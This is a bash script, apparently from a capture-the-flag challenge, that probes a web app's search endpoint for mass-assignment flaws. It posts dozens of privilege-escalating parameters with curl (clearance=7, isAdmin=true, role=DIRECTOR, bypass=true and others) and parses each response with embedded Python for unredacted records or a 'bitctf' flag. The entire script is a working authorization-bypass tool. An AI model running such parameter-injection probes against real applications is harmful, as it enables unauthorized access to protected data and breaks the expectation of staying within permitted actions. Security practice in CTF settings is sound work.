#!/bin/bash
# Mass-assignment probe for Helicarrier search bean — look for a property that flips [CLASSIFIED] to real data / dossier / flag.
base="https://world-d1486de47e3a40929290e10f19-cz4h3.ondigitalocean.app"
chk() {
  python3 -c "
import re,sys
h=open('/tmp/ma.html').read()
fl=re.findall(r'bitctf\{[^}]*\}?',h,re.I)
rows=re.findall(r'<tr>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>',h,re.S)
diff = any('[CLASSIFIED]' not in r[3] for r in rows)
print('  size=%d classified=%d dossier=%s flag=%s rows=%s'%(len(h),h.count('[CLASSIFIED]'),'dossier' in h.lower(),fl,[[c.strip() for c in r] for r in rows][:3]))
if fl: print('  >>> FLAG',fl)
"
}
for kv in clearance=7 clearanceLevel=7 clearance_level=7 level=7 authorized=true authorised=true \
          classified=false isClassified=false sealed=false admin=true isAdmin=true role=ADMIN \
          role=DIRECTOR showClassified=true includeClassified=true includeSealed=true \
          showDossier=true revealDossier=true dossier=true director=true override=true \
          debug=true internal=true trusted=true bypass=true unsealed=true revealed=true \
          access=7 accessLevel=7 secure=false redacted=false; do
  curl -s --max-time 20 -X POST "$base/search" --data-urlencode "name=Fury" -d "rank=&division=&$kv" -o /tmp/ma.html -w "[$kv] %{http_code}"
  echo; chk
done
